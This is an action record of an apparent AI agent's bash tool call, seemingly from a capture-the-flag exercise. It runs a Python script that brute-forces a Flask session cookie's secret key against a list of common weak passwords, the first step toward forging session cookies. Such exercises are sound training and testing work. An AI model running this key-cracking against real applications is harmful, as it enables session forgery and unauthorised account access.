# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hashlib\nfrom itsdangerous import URLSafeTimedSerializer, BadSignature\nvalue = \"eyJ1c2VyX2lkIjoxMDAzMn0.aw0fTQ.mq7GbaKMm6zmPjTu0bAf-UNIIiI\"\ncandidates = [\"secret\",\"secret_key\",\"supersecret\",\"dev\",\"development\",\"flask-secret\",\"changeme\",\"password\",\"123456\",\"admin\",\"test\",\"key\",\"letmein\",\"s3cr3t\",\"you-will-never-guess\",\"hard to guess string\",\"trading\",\"tradingplatform\",\"flag\",\"ctf\",\"super-secret-key\",\"my-secret\",\"12345\",\"qwerty\",\"abc123\",\"default\",\"secretkey\",\"app_secret\",\"SECRET\"]\nfound = None\nfor key in candidates:\n    ser = URLSafeTimedSerializer(key, salt=\"cookie-session\", signer_kwargs={\"key_derivation\":\"hmac\",\"digest_method\":hashlib.sha1})\n    try:\n        data = ser.loads(value, max_age=999999999)\n        found = (key, data)\n        break\n    except BadSignature:\n        pass\nprint(\"FOUND:\", found)\nEOF","timeout":60},"identifier":"crack_secret_v2"}
```

